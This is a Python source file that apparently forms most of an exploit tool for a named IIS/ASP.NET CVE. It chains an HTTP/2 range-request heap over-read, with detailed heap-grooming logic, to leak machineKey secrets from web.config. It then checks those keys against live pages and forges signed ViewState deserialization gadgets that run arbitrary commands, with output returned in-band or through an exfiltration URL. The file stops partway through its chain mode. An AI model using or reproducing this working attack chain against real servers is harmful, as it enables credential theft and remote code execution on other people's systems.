_CACHEBUST = True


def cache_bust(path):
    if not _CACHEBUST:
        return path
    return f"{path}{'&' if '?' in path else '?'}{os.urandom(4).hex()}"


def prepare_vehicle(cli, path):
    snapshots, statuses = [], []
    for hit in (1, 2):
        st, hdr, body = cli.request(cache_bust(path))
        statuses.append(st)
        if st != 200:
            return None, None, f"hit {hit}: HTTP {st}", hdr, statuses
        encoding = hdr.get("content-encoding", "identity").lower()
        if encoding != "identity":
            return (None, None, f"hit {hit}: content-encoding {encoding}",
                    hdr, statuses)
        size = len(body)
        if not (MIN_VEHICLE <= size <= MAX_VEHICLE):
            return (None, None,
                    f"hit {hit}: size {size} outside [{MIN_VEHICLE}, {MAX_VEHICLE}]",
                    hdr, statuses)
        cl = hdr.get("content-length")
        try:
            if cl and int(cl) != size:
                return (None, None, f"hit {hit}: Content-Length {cl} != body {size}",
                        hdr, statuses)
        except ValueError:
            return (None, None, f"hit {hit}: invalid Content-Length {cl!r}",
                    hdr, statuses)
        snapshots.append((body, hdr))
    if sha256_hex(snapshots[0][0]) != sha256_hex(snapshots[1][0]):
        return (None, None, "vehicle changed between the two cache hits",
                snapshots[1][1], statuses)
    body, hdr = snapshots[1]
    return len(body), body, None, hdr, statuses


def pull_config_behind(cli, short_name):
    statuses = []
    for _ in range(2):
        try:
            st, _hdr, _body = cli.request(f"/{short_name}")
            statuses.append(st)
        except StreamReset as e:
            statuses.append(str(e))
    return statuses


def over_read(cli, vehicle, vehicle_body, n):
    size = len(vehicle_body)
    rng = f"bytes={size}-,{n}-"
    st, hdr, body = cli.request(cache_bust(vehicle), [("range", rng)])
    if st != 206:
        return (st, None, None, None,
                {"response_body_length": len(body),
                 "response_sha256": sha256_hex(body)},
                "trigger did not return HTTP 206")
    parts = parse_multipart(body, hdr.get("content-type"))
    idx, stale, reason, evidence = find_stale_part(parts, n, vehicle_body, body)
    if parts is None and hdr.get("content-range"):
        # Not multipart at all: the unsatisfiable range was dropped cleanly and
        # a normal single-range 206 came back. That is non-vulnerable behavior.
        evidence["single_part_content_range"] = hdr["content-range"]
        reason = (f"single-part 206 (Content-Range: {hdr['content-range']}); "
                  f"unsatisfiable range dropped cleanly")
    return st, parts, idx, stale, evidence, reason


# Placement model (debugger-verified with cdb/!heap on Server 2022 20348.405):
#  * IIS's user-mode file cache keeps file contents in its own growable,
#    non-LFH NT heap inside w3wp. A file's content is allocated on its SECOND
#    request; a single request (GET, HEAD or a 1-byte range) allocates nothing.
#  * The target (web.config via its 8.3 name) is allocated once, on the pull.
#    It takes the first free space that fits; otherwise it is carved at the
#    frontier, right behind the most recent allocation.
#  * The heap's first segment is small (64 KB reserved). In a fresh worker
#    ~58 KB of it is still free, behind blocks IIS cached at startup (e.g. its
#    404 error page). A target smaller than that fills it and lands behind no
#    vehicle (lab: a 33 KB web.config); a larger one goes to the frontier
#    (lab: an 83 KB web.config).
# Fill-first placement therefore caches EVERY vehicle before the pull, smallest
# first: small vehicles use up leftover space, and the largest is carved last,
# at the frontier, where the target then lands right behind it (or a small
# block behind it, e.g. the 404 page cached by the pull itself). Sizes come
# from a 1-byte range request first, which allocates nothing, so the order can
# be chosen before anything is cached.
#
# Each vehicle is probed with one over-read right after it is cached. A
# "frontier" signature (zero-filled or uncommitted memory directly behind)
# means it was just carved at the end of the heap (see sweep_rank).
PROBE_N = 2048
FRONTIER_ZERO_RATIO = 0.90

# Sweep order: larger vehicles first. The largest is cached last, so it is the
# likeliest to have the target carved right behind it, and a vehicle reads at
# most (size - MIN_VEHICLE) bytes past its end, so one under SWEEP_SMALL can
# rarely reach a machineKey ~12 KB into web.config. A frontier signature puts a
# large vehicle first (it was just carved at the end of the heap). On a small
# vehicle it usually marks the end of a partly used heap segment, not the
# frontier the target is carved at (lab: 6-9 KB vehicles with uncommitted
# memory behind them in warm workers), so it is ignored there.
SWEEP_SMALL = 16 * 1024


def sweep_rank(item):
    _vehicle, body, report = item
    size = len(body)
    if size < SWEEP_SMALL:
        tier = 2
    elif report["probe"]["frontier"]:
        tier = 0
    else:
        tier = 1
    return tier, -size


_CONTENT_RANGE_TOTAL_RE = re.compile(r"bytes\s+\d+-\d+/(\d+)\s*$", re.I)


def size_vehicle(cli, path):
    """Learn a vehicle's size with ONE 1-byte range request, which does not
    make IIS cache the file. Returns (size, reason); size is None if the
    vehicle is unsuitable."""
    st, hdr, body = cli.request(cache_bust(path), [("range", "bytes=0-0")])
    if st == 206:
        match = _CONTENT_RANGE_TOTAL_RE.match(hdr.get("content-range", "").strip())
        if not match:
            return None, (f"206 without a usable Content-Range "
                          f"({hdr.get('content-range')!r})")
        size = int(match.group(1))
    elif st == 200:
        size = len(body)  # range ignored; the full body came back
    else:
        return None, f"HTTP {st}"
    if not (MIN_VEHICLE <= size <= MAX_VEHICLE):
        return None, f"size {size} outside [{MIN_VEHICLE}, {MAX_VEHICLE}]"
    return size, None


def qualify_vehicle(cli, vehicle, plan):
    """Fetch the vehicle twice (caching it if cold). Returns (report, body,
    state) where state is None on success."""
    report = {"path": vehicle, "qualified": False, "placement": []}
    try:
        size, body, reason, headers, cache_statuses = prepare_vehicle(cli, vehicle)
    except StreamReset as error:
        report["reason"] = str(error)
        log(f"[-] {vehicle}: qualification reset ({error})")
        return report, None, TrialState.SKIPPED
    except (H2Error, OSError) as error:
        report["reason"] = str(error)
        return report, None, TrialState.INCONCLUSIVE
    if size is None:
        report["reason"] = reason
        log(f"[-] {vehicle}: unsuitable ({reason})")
        return report, None, TrialState.SKIPPED

    report.update({"qualified": True, "size": size,
                   "cache_statuses": cache_statuses,
                   "vehicle_sha256": sha256_hex(body)})
    log(f"[+] Vehicle: {vehicle} ({size} bytes, {size // 1024} KB) — "
        f"cached {cache_statuses}")
    _interesting, hints = diag_line(headers)
    if hints:
        log(f"    PROXY/CDN hints: {', '.join(hints)}")
    if plan.app_base and not vehicle.lower().startswith(plan.app_base.lower() + "/"):
        report["outside_app_base"] = True
        log(f"    [!] Vehicle is outside the target application ({plan.app_base}/). "
            f"If that application has its own app pool, this vehicle lives in a "
            f"different worker process and can never sit next to its web.config. "
            f"Pin --vehicle {plan.app_base}/<static file 4-256 KB>.")
    return report, body, None


def probe_vehicle(cli, result, vehicle, body, markers):
    """One over-read at PROBE_N: is the target already behind this vehicle,
    and does the vehicle sit at a heap frontier? Read-only, no target pull."""
    n = min(PROBE_N, len(body) - 1)
    probe = {"n": n, "outcome": None, "zero_ratio": None,
             "target": False, "frontier": False}
    try:
        status, parts, _idx, stale, evidence, _why = over_read(cli, vehicle, body, n)
    except StreamReset:
        probe.update(outcome="rst", frontier=True)
        return probe
    if status == 206 and parts is None and "single_part_content_range" in evidence:
        probe["outcome"] = "single"
        return probe
    if stale is None:
        probe["outcome"] = f"no-wrap (HTTP {status})"
        return probe
    result["vulnerable_signature"] = True
    tail = stale["data"][-n:]
    behind = tail[16:]  # skip the next heap entry header
    zero_ratio = behind.count(0) / max(1, len(behind))
    probe.update(outcome="wrapped", zero_ratio=round(zero_ratio, 3),
                 target=any(m in tail for m in markers),
                 frontier=zero_ratio >= FRONTIER_ZERO_RATIO)
    return probe


def describe_probe(probe):
    if probe["outcome"] == "rst":
        what = "stream reset (uncommitted memory right behind) -> heap frontier"
    elif probe["outcome"] == "wrapped":
        pct = f"{probe['zero_ratio']:.0%} zero-filled behind"
        what = (f"{pct} -> heap frontier (likely just allocated)"
                if probe["frontier"] else f"{pct} -> another allocation behind")
    elif probe["outcome"] == "single":
        what = "clean single-part 206 -> non-vulnerable path"
    else:
        what = probe["outcome"]
    if probe["target"]:
        what += "; TARGET MARKER ALREADY BEHIND IT"
    return f"    probe N={probe['n']}: {what}"


def pull_target(cli, plan, report, why):
    log(f"    [*] {why}")
    for candidate in plan.file_candidates:
        statuses = pull_config_behind(cli, candidate.lstrip("/"))
        report["placement"].append({"path": candidate, "statuses": statuses})
        log(f"    GET /{candidate.lstrip('/')} x2 -> {statuses}")


def sweep_and_report(cli, result, args, vehicle, body, report, plan):
    stats, error = sweep_vehicle(cli, result, args, vehicle, body,
                                 plan.expect_markers)
    report["sweep"] = stats
    log(f"    Sweep statistics: {stats['reqs']} requests — "
        f"{stats['ok206']}x 206 ({stats['stale']}x exact wrapped, "
        f"{stats['single']}x clean single-part), "
        f"{stats['no206']}x without 206, {stats['reset']}x RST, "
        f"{stats['err']}x connection errors"
        + (f" — reach bisected to N={stats['reach']}" if "reach" in stats else "")
        + (" — stopped early" if stats.get("stopped_early") else ""))
    if error:
        report["reason"] = error
        return TrialState.INCONCLUSIVE
    if result["target_marker_observed"]:
        log("[+] Primitive observed and requested target marker found in an "
            "out-of-bounds tail.")
        return TrialState.CONFIRMED
    if stats["stale"]:
        log("    [i] Primitive confirmed, but the target is not in this "
            "vehicle's out-of-bounds tail.")
        return TrialState.CONFIRMED
    if stats["ok206"] and stats["single"] == stats["ok206"]:
        log("    [i] Every trigger got a clean single-part 206: this vehicle's "
            "range requests are handled by a non-vulnerable path (http.sys "
            "kernel URI cache if --no-cachebust is set, otherwise likely a "
            "patched host).")
    return TrialState.COMPLETE


def execute_target_plan(client, result, args, plan):
    """Fill-first placement (see the placement model above PROBE_N).

    1. Size every vehicle with a 1-byte range request (allocates nothing).
    2. Cache them all, smallest first, probing each right after caching. A
       vehicle whose probe already shows the target (cached by an earlier
       pull) is swept at once.
    3. Pull the target once.
    4. Sweep in sweep_rank order (large frontier vehicles, then other large
       vehicles, then small ones; largest first within each group).
    Stop as soon as target_found()."""
    def inconclusive(report):
        result["trial_inconclusive"] = True
        result["inconclusive_reason"] = report.get("reason", "connection error")

    sized = []
    for vehicle in plan.vehicles:
        try:
            size, reason = size_vehicle(client, vehicle)
        except StreamReset as error:
            size, reason = None, f"size probe reset ({error})"
        except (H2Error, OSError) as error:
            report = {"path": vehicle, "qualified": False, "reason": str(error),
                      "placement": []}
            result["vehicles_tried"].append(report)
            return inconclusive(report)
        if size is None:
            result["vehicles_tried"].append(
                {"path": vehicle, "qualified": False, "reason": reason,
                 "placement": []})
            log(f"[-] {vehicle}: unsuitable ({reason})")
            continue
        sized.append((size, vehicle))
    sized.sort(key=lambda item: item[0])  # stable: equal sizes keep plan order
    result["fill_order"] = [vehicle for _size, vehicle in sized]
    if sized:
        log(f"\n[*] Fill order, smallest first ({len(sized)} vehicle(s); the "
            f"last is cached right before the pull): "
            + ", ".join(f"{v} ({s // 1024} KB)" for s, v in sized))

    usable = []
    for _size, vehicle in sized:
        report, body, state = qualify_vehicle(client, vehicle, plan)
        result["vehicles_tried"].append(report)
        if state is TrialState.INCONCLUSIVE:
            return inconclusive(report)
        if body is None:
            continue
        try:
            probe = probe_vehicle(client, result, vehicle, body, plan.expect_markers)
        except (H2Error, OSError) as error:
            report["reason"] = str(error)
            return inconclusive(report)
        report["probe"] = probe
        log(describe_probe(probe))
        if probe["outcome"] == "single":
            continue
        usable.append((vehicle, body, report))
        if probe["target"]:
            log(f"[*] The target is already cached behind {vehicle}; sweeping it")
            state = sweep_and_report(client, result, args, vehicle, body, report, plan)
            if state is TrialState.INCONCLUSIVE:
                return inconclusive(report)
            if target_found(result, plan):
                return
            log(f"    [i] Part of the target is behind {vehicle} but no "
                f"validationKey is readable: likely a stale copy freed when the "
                f"file cache evicted it (its inner pages released). Continuing "
                f"to a fresh pull; {vehicle} is swept again afterwards.")

    if not usable:
        return
    last = usable[-1][0]
    frontier = [v for v, _body, r in usable if r["probe"]["frontier"]]
    result["target_pulled_behind"] = last
    result["last_frontier_vehicle"] = frontier[-1] if frontier else None
    pull_target(client, plan, usable[-1][2],
                f"All {len(usable)} vehicle(s) cached (last: {last}); pulling "
                f"the target now")

    for vehicle, body, report in sorted(usable, key=sweep_rank):
        log(f"[*] Sweeping {vehicle} for the target")
        state = sweep_and_report(client, result, args, vehicle, body, report, plan)
        if state is TrialState.INCONCLUSIVE:
            return inconclusive(report)
        if target_found(result, plan):
            return


def target_found(result, plan):
    """Stop condition. For web.config (a <machineKey marker is expected) a
    marker is not enough: a validationKey must have been read. The file cache
    evicts idle entries, and the freed block keeps only its first page(s)
    committed: a stale copy then shows the config's start (lab: connection
    strings) while every read reaching the machineKey resets. A web.config
    without an explicit key never satisfies this and is swept in full."""
    if not result["target_marker_observed"]:
        return False
    if b"<machineKey" in plan.expect_markers:
        return bool(result["leaks"].get("validationKey"))
    return True


def report_http2_failure(host, port, tls, insecure, error):
    log(f"[-] No HTTP/2 to the target:\n{error}")
    status, headers = h1_probe(host, port, tls, insecure=insecure)
    log(f"[i] HTTP/1.1 counter-probe: {status}")
    for name in ("server", "alt-svc", "x-powered-by", "via"):
        if name in headers:
            log(f"    {name}: {headers[name][:80]}")
    if "alt-svc" in headers and "h3" in headers["alt-svc"]:
        log("[i] Alt-Svc advertises HTTP/3; this client does not cover QUIC.")
    return {"target": f"{host}:{port}", "http2": False}, 2


def probe_target(client, host, port, base_path):
    status, headers, _body = client.request(base_path)
    log(f"[+] HTTP/2 active — GET {base_path} -> {status}")
    interesting, _proxy_hints = diag_line(headers)
    if interesting:
        log("[i] Headers: " + ", ".join(
            f"{name}={value[:60]}" for name, value in interesting.items()))
    return {"target": f"{host}:{port}", "probe_only": True,
            "http2": True, "status": status}, 0


def log_target_result(result):
    if result["vulnerable_signature"]:
        marker_status = ("observed" if result["target_marker_observed"]
                         else "not observed")
        log(f"[+] Confirmed primitive; requested target marker {marker_status}.")
        if not result["target_marker_observed"]:
            def fired(v):
                return bool(v.get("sweep", {}).get("stale")
                            or (v.get("probe") or {}).get("outcome") == "wrapped")
            confirmed = [v["path"] for v in result["vehicles_tried"] if fired(v)]
            confirmed_in_app = [v["path"] for v in result["vehicles_tried"]
                                if fired(v) and not v.get("outside_app_base")]
            if confirmed and not confirmed_in_app:
                log(f"[!] Every vehicle that fired ({confirmed}) is OUTSIDE the "
                    f"target application. If that application has its own app "
                    f"pool, its web.config is in a different worker process and "
                    f"cannot be reached from these. Pin --vehicle "
                    f"<app>/<CSS/JS/text file, 4-256 KB> inside the application.")
            log(f"[i] Placement, not the bug, is what failed: the over-read only "
                f"sees the memory right behind each vehicle's cached buffer, and "
                f"none of {confirmed} had the target there. The target is "
                f"cached once, the first time its short name is pulled, in the "
                f"first free heap space that fits (else right behind the newest "
                f"allocation). All vehicles were cached first to use up free "
                f"space; it still fit a gap behind something else, or the pull "
                f"came after it was already cached elsewhere. Retry once the "
                f"app pool has recycled or idled out (fresh worker, target "
                f"uncached), ideally with more or larger static files as "
                f"vehicles.")
    elif result.get("trial_inconclusive"):
        log("[-] Trial inconclusive after a connection error.")
    else:
        log("[-] No exact request-bound wrapped range with the tested "
            "vehicles/N values. HTTP 206 alone is not a vulnerability conclusion.")
        if not any(v.get("qualified") and not v.get("outside_app_base")
                   for v in result["vehicles_tried"]):
            log("[i] No vehicle inside the target application qualified. Pin one "
                "with --vehicle <app>/<static file 4-256 KB> (same app pool as "
                "the target web.config).")


def validate_leaked_keys(result, args, host, port, tls):
    """Check every leaked validationKey against a real page (read-only)."""
    keys = result["leaks"].get("validationKey") or []
    if not keys:
        return
    path = args.verify_page
    body = fetch_page(host, port, tls, path, timeout=args.timeout,
                      insecure=args.insecure, max_body=args.max_body)
    if body is None:
        log(f"[-] Key validation: could not fetch {path}")
        return
    viewstate = _VIEWSTATE_RE.search(body)
    generator = _GENERATOR_RE.search(body)
    if not viewstate:
        log(f"[-] Key validation: {path} returned no signed __VIEWSTATE; "
            f"point --verify-page at an ASP.NET page of the same application")
        return

    generator_hex = (generator.group(1).rjust(8, "0") if generator else None)
    for key_hex in keys:
        match = verify_viewstate_mac(viewstate.group(1), key_hex,
                                     generator_hex, path)
        record = {
            "page": path, "viewstate_generator": generator_hex,
            "legacy_generator_available": generator_hex is not None,
            "validation_key_prefix": key_hex[:16], "verified": bool(match),
        }
        if match:
            record.update(match)
            result["viewstate_signing_key_verified"] = True
            result["application_path_validated"] = True
            for assessment in result["machine_key_assessments"]:
                assessment["application_path_validated"] = True
                assessment["key_validation_succeeded"] = True
            if match["compatibility_mode"] == "Framework45":
                detail = (f"{match['validation_algorithm']} over the encrypted "
                          f"ViewState, key derived via {match['kdf']}")
            else:
                detail = (f"{match['validation_algorithm']}, "
                          f"modifier={match['mac_key_modifier']}, "
                          f"generator={generator_hex}")
            log(f"[!] Leaked validationKey VERIFIED against {path}: it "
                f"reproduces the application's own __VIEWSTATE MAC "
                f"({match['compatibility_mode']}; {detail}).")
        else:
            log(f"[i] Leaked validationKey did NOT reproduce the __VIEWSTATE "
                f"MAC of {path}. The key may belong to another application, or "
                f"the page uses a different machineKey compatibilityMode.")
        result["key_validation"].append(record)


def run_leak(target, args):
    """Run the complete leak chain against one target. Returns (result, code)."""
    global _CACHEBUST
    _CACHEBUST = not getattr(args, "no_cachebust", False)
    if not _HAVE_H2:
        raise SystemExit("[!] leak/chain mode needs the 'h2' package:\n"
                         "    pip install h2")
    parsed = urlsplit(target if "//" in target else "//" + target, scheme="https")
    tls = parsed.scheme == "https"
    host = parsed.hostname
    port = parsed.port or (443 if tls else 80)
    base_path = parsed.path or "/"

    log(f"\n[*] i2b leak (CVE-2026-145705) — {host}:{port} "
        f"({'TLS/h2' if tls else 'h2c'})")
    try:
        client = H2Client(host, port, tls=tls, timeout=args.timeout,
                          insecure=args.insecure, max_body=args.max_body)
    except H2Error as error:
        return report_http2_failure(host, port, tls, args.insecure, error)

    try:
        if args.probe:
            try:
                return probe_target(client, host, port, base_path)
            except (H2Error, OSError) as error:
                # e.g. h2c prior-knowledge against IIS on :80 -> server closes.
                return report_http2_failure(host, port, tls, args.insecure, error)

        log("[+] HTTP/2 active; starting one ordered trial per vehicle")
        result = new_target_result(host, port)
        discovered = []
        if not args.vehicle:
            seeds = [base_path] + (["/" + args.verify_page.lstrip("/")]
                                   if args.verify_page else [])
            discovered = discover_linked_assets(client, list(dict.fromkeys(seeds)),
                                                max_pages=max(0, args.crawl))
        result["discovered_assets"] = discovered
        execute_target_plan(client, result, args,
                            build_target_plan(args, base_path, discovered))
        if args.verify_page:
            validate_leaked_keys(result, args, host, port, tls)
        log_target_result(result)

        if args.json:
            with open(args.json, "w", encoding="utf-8") as output:
                json.dump(result, output, indent=2)
        return result, (0 if result["vulnerable_signature"] else 1)
    finally:
        client.close()


# ==========================================================================
# Mode runners: check / exec / chain
# ==========================================================================

def _fetch_page_state(target, page_path, args):
    """GET the WebForms page; return (url, html, hidden, viewstate, generator).

    --generator overrides the page's __VIEWSTATEGENERATOR (legacy MAC modifier).
    """
    url = page_url(target, page_path)
    html, status = http_get(url, args.insecure, args.timeout)
    if status != 200:
        raise SystemExit(f"[!] GET {url} -> HTTP {status}; "
                         f"need a live WebForms page emitting __VIEWSTATE")
    hidden = extract_hidden(html)
    viewstate = hidden.get("__VIEWSTATE")
    gen = getattr(args, "generator", None) or hidden.get("__VIEWSTATEGENERATOR")
    if gen:
        gen = gen.rjust(8, "0").upper()
    if not viewstate:
        raise SystemExit(f"[!] {url} returned no __VIEWSTATE; "
                         f"is --page pointing at an ASP.NET WebForms page?")
    return url, html, hidden, viewstate, gen


def _describe(scheme, params):
    if scheme == "legacy":
        return f"legacy / {params['alg']} / modifier={params['modifier_label']}"
    return (f"framework45 / {params['alg']} / context={params['context_name']} / "
            f"key_length={params['key_length']} / prf={params['prf']().name}")


def _check_decryption(viewstate, matches, args, decryption_key_hex):
    """For a framework45 match, confirm the decryptionKey decrypts the page's
    own ViewState. Returns True/False, or None when not applicable."""
    fw45 = [p for s, p in matches if s == "framework45"]
    if not fw45 or not decryption_key_hex:
        return None
    return verify_decryption_key(viewstate, decryption_key_hex, fw45[0],
                                 args.decryption_alg)


def run_check_mode(target, args):
    """Verify a known validationKey (and decryptionKey) against the live page."""
    page = args.page
    log(f"[*] check mode — verifying validationKey against {page}")
    url, _html, _hidden, viewstate, gen = _fetch_page_state(target, page, args)
    log(f"[*] live generator: {gen}")
    master = bytes.fromhex(args.validation_key)
    matches = detect_scheme(viewstate, master, gen, page)
    if not matches:
        log("[-] NO MATCH — this validationKey does not reproduce the page's "
            "__VIEWSTATE MAC (wrong key, ViewStateUserKey in use, or "
            "unexpected crypto).")
        return 1
    for scheme, params in matches:
        log(f"[+] MATCH: {_describe(scheme, params)}")
    if matches[0][0] == "framework45":
        ok = _check_decryption(viewstate, matches, args, args.decryption_key)
        if ok is None:
            log("[!] Framework45 ViewState is encrypted: exec also needs "
                "--decryption-key. Re-run check with it to verify.")
            return 1
        if not ok:
            log(f"[-] decryptionKey does NOT decrypt the page's ViewState "
                f"({args.decryption_alg}); exec would fail.")
            return 1
        log(f"[+] decryptionKey verified: decrypts the page's ViewState to an "
            f"ObjectStateFormatter stream ({args.decryption_alg}).")
    log("[+] Keys are live for this application path. Add -c to execute.")
    return 0


def _exfil_body(args):
    """GET --exfil-url; return body if 200 and non-empty, else None."""
    try:
        body, st = http_get(args.exfil_url, args.insecure, args.timeout)
    except SystemExit as e:
        log(f"    {e}")
        return None
    return body if st == 200 and body.strip() else None


def _forge_and_deliver(target, args, validation_key, page,
                       decryption_key=None):
    """Forge a MAC-valid (and, for Framework45, encrypted) __VIEWSTATE for
    `page` and deliver it. Returns (exit_code, result_dict)."""
    master = bytes.fromhex(validation_key)
    dkey = bytes.fromhex(decryption_key) if decryption_key else None
    url, html, hidden, viewstate, gen = _fetch_page_state(target, page, args)
    log(f"[*] target page: {url}")
    log(f"[*] live generator: {gen}")

    # --- pick the signing scheme + params (before building anything) ---
    matches = detect_scheme(viewstate, master, gen, page)
    scheme, params = args.scheme, None
    if matches:
        if scheme and scheme != matches[0][0]:
            log(f"[!] --scheme {scheme} forced, but page MAC matches "
                f"{matches[0][0]}; using forced scheme with default params")
        else:
            scheme, params = matches[0]
            log(f"[*] MAC scheme verified against live page: "
                f"{_describe(scheme, params)}")
    if scheme is None:
        if not args.force:
            raise SystemExit(
                "[!] validationKey does NOT reproduce the page's __VIEWSTATE "
                "MAC — wrong key or unexpected crypto. Refusing to fire.\n"
                "    Re-run with --force to send anyway (will likely 500).")
        scheme = "legacy" if gen else "framework45"
        log(f"[!] no MAC match; --force -> heuristic scheme {scheme}")
    if params is None:
        if scheme == "legacy" and not gen:
            raise SystemExit("[!] legacy scheme needs a __VIEWSTATEGENERATOR "
                             "(page did not emit one; pass --generator)")
        params = default_params(scheme, master, gen, page, args.validation_alg)

    if scheme == "framework45":
        if not dkey:
            raise SystemExit(
                "[!] Page uses Framework45 (encrypted ViewState). Supply "
                "--decryption-key; a MAC-only forgery cannot work here.")
        if matches and not verify_decryption_key(
                viewstate, decryption_key, params, args.decryption_alg):
            if not args.force:
                raise SystemExit(
                    f"[!] decryptionKey does not decrypt the page's own "
                    f"ViewState ({args.decryption_alg}). Refusing to fire "
                    f"(--force to override, or try --decryption-alg).")
            log("[!] decryptionKey unverified; --force set, continuing")
        else:
            log(f"[*] decryptionKey verified against the page's ViewState "
                f"({args.decryption_alg})")

    # --- build + sign the gadget ---
    def forge(bf_blob):
        payload = osf_wrap(bf_blob)
        log(f"[*] BF blob: {len(bf_blob)} bytes; OSF payload: {len(payload)} bytes")
        if scheme == "legacy":
            signed = sign_legacy(payload, master, params)
            log(f"[*] signed legacy/{params['alg']} "
                f"(modifier={params['modifier_label']})")
        else:
            signed = sign_framework45(payload, master, params, dkey,
                                      args.decryption_alg)
            log(f"[*] encrypted ({args.decryption_alg}) + signed framework45/"
                f"{params['alg']} (context={params['context_name']}, "
                f"kl={params['key_length']})")
        encoded = base64.b64encode(signed).decode()
        log(f"[*] forged __VIEWSTATE ({len(encoded)} b64 chars)")
        return signed, encoded

    gadget = resolve_gadget(args)
    inband = None
    if args.blob:
        bf_blob = Path(args.blob).read_bytes()
        log(f"[*] using pre-made blob: {args.blob} ({len(bf_blob)} bytes)")
    elif gadget == "xaml":
        inband = new_inband_spec(args.wait)
        bf_blob = build_tfrp_blob(build_inband_xaml(args.command, inband))
        log(f"[*] in-band gadget: TextFormattingRunProperties -> XAML, runs "
            f"cmd /c {args.command!r}; its output comes back in the POST "
            f"response (waits up to {args.wait:g} s)")
    else:
        bf_blob = gen_blob(args.command, args.harness, args.rawcmd)
    signed, viewstate_b64 = forge(bf_blob)

    result = {"scheme": scheme, "signed_bytes": len(signed),
              "gadget": "blob" if args.blob else gadget, "posted": False,
              "output": None, "exfil": None, "post_status": None}

    if args.print_viewstate:
        print(viewstate_b64)
        result["printed_only"] = True
        return 0, result

    # A pre-existing exfil file would make any run look successful.
    if args.exfil_url:
        stale = _exfil_body(args)
        if stale is not None:
            log(f"[!] {args.exfil_url} already returns content BEFORE firing; "
                f"its content cannot prove execution. Use a fresh filename.")
            if not args.force:
                return 1, result

    # --- deliver ---
    form = {
        "__EVENTTARGET": "",
        "__EVENTARGUMENT": "",
        "__VIEWSTATEGENERATOR": gen or "",
    }
    if "__EVENTVALIDATION" in hidden:
        form["__EVENTVALIDATION"] = hidden["__EVENTVALIDATION"]
    for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*>', html):
        name = m.group(1)
        if name.startswith("__") or name in form:
            continue
        vm = re.search(r'name="' + re.escape(name) + r'"[^>]*value="([^"]*)"', html)
        form[name] = vm.group(1) if vm else ""

    def deliver(encoded, timeout):
        post = dict(form, __VIEWSTATE=encoded)
        log(f"[*] POSTing to {url} ({len(post)} fields)")
        resp, status = http_post(url, post, args.insecure, timeout)
        log(f"[*] POST -> HTTP {status}, {len(resp)} bytes")
        result["posted"] = True
        result["post_status"] = status
        return resp, status

    if inband:
        # The request thread waits for the command; outlast it.
        resp, status = deliver(viewstate_b64, max(args.timeout, args.wait + 15))
        started, output = extract_inband_output(inband, resp)
        if started and output is None:
            result["inband_started"] = True
            _post_verdict(status, resp, "xaml")
            log(f"[!] The command STARTED (begin marker received) but its output "
                f"did not come back: most likely it outlived --wait "
                f"{args.wait:g} s and still holds its output file open. It keeps "
                f"running; its output collects in {inband['tmp']} (left behind). "
                f"Not re-firing. Re-run with a larger --wait for output.")
            if not args.exfil_url:
                return 0, result
        elif output is not None:
            result["output"] = output
            log(f"[+] Command executed; output returned in-band "
                f"({len(output)} chars):")
            if output.strip():
                print(output.rstrip("\r\n"))
            else:
                log("[i] (the command printed nothing)")
            if not args.exfil_url:
                return 0, result
        else:
            # No begin marker: the gadget failed before launching anything.
            verdict = _post_verdict(status, resp, "xaml")
            if verdict == "rejected":
                return 1, result
            if args.gadget != "auto":
                log("[-] No in-band output (--gadget xaml, no fallback). The "
                    "target may lack Microsoft.PowerShell.Editor (Windows "
                    "PowerShell ISE; absent on Server Core) or the WPF XAML "
                    "reader. Retry with --gadget tcd plus an out-of-band check.")
                if not args.exfil_url:
                    return 1, result
            else:
                log("[!] No in-band output and no begin marker: the XAML gadget "
                    "failed before launching the command (it flushes the marker "
                    "first), e.g. Microsoft.PowerShell.Editor or the WPF XAML "
                    "reader is missing. Nothing ran; falling back to the "
                    "TypeConfuseDelegate gadget (blind).")
                signed, viewstate_b64 = forge(
                    gen_blob(args.command, None, args.rawcmd))
                result.update(gadget="tcd", fallback_from="xaml",
                              signed_bytes=len(signed))
                resp, status = deliver(viewstate_b64, args.timeout)
                if _post_verdict(status, resp, "tcd") == "rejected":
                    return 1, result
    else:
        resp, status = deliver(viewstate_b64, args.timeout)
        if _post_verdict(status, resp, "tcd") == "rejected":
            return 1, result

    # --- exfil ---
    if args.exfil_url:
        for i in range(6):
            time.sleep(1)
            body = _exfil_body(args)
            if body is not None:
                log(f"[+] EXFIL via {args.exfil_url}:")
                print(body)
                result["exfil"] = body
                return 0, result
            log(f"[*] exfil attempt {i + 1}: not there yet")
        log("[-] exfil file not retrieved. The app pool identity (IIS APPPOOL\\"
            "<pool>) usually cannot write to the web root; the in-band gadget "
            "(--gadget auto/xaml) returns output without it.")
        return (0 if result["output"] is not None else 1), result

    log("[*] Delivered with the blind TypeConfuseDelegate gadget; execution is "
        "unconfirmed. Verify with an out-of-band callback, or use --gadget "
        "auto/xaml for in-band output.")
    return 0, result


def _post_verdict(status, resp, gadget):
    """Explain a delivery response. Returns 'ok' (< 400), 'rejected' (MAC or
    decryption failure: nothing ran), 'threw' (deserialization threw) or
    'error'."""
    if status < 400:
        return "ok"
    text = re.sub(r"<[^>]+>", " ", resp)
    text = re.sub(r"\s+", " ", text).strip()
    log(f"[*] server says: {text[:400]}")
    if re.search(r"validation of viewstate mac failed", text, re.I):
        log("[-] The server REJECTED the ViewState before deserializing "
            "(MAC/decryption failure) — the gadget did not run.")
        return "rejected"
    threw = re.search(r"state information is invalid|viewstate.{0,40}"
                      r"(corrupt|invalid)", text, re.I)
    if gadget == "tcd":
        if threw:
            # ObjectStateFormatter wraps ANY deserialization exception in this
            # message, including the TypeConfuseDelegate throw that happens
            # AFTER Process.Start has run. Lab-verified: command executed while
            # the server returned exactly this. It is not proof of rejection.
            log("[i] 'State information is invalid' = deserialization threw. "
                "With a MAC-verified key this is the expected post-execution "
                "throw of the TypeConfuseDelegate gadget, not a rejection.")
        else:
            log("[i] A 500 after delivery is expected for this gadget: the "
                "command runs during deserialization, then the confused "
                "delegate throws.")
    elif threw:
        log("[i] Deserialization threw before the in-band gadget answered.")
    return "threw" if threw else "error"


def run_exec_mode(target, args):
    page = args.page
    log(f"[*] exec mode — forging ViewState for {page} with provided key")
    code, result = _forge_and_deliver(target, args, args.validation_key, page,
                                      args.decryption_key)
    if args.json:
        result["mode"] = "exec"
        result["target"] = target
        with open(args.json, "w", encoding="utf-8") as output:
            json.dump(result, output, indent=2)
    return code


def run_chain_mode(target, args):
    """Leak the keys, verify candidates against the page, then exec."""
    page = args.page
    log(f"[*] chain mode — leak -> verify -> exec against {page}\n")

    # Infer the application base from --page so the leak leg targets the same
    # application that owns the page. The over-read vehicle should also be a
    # static file of the same application.
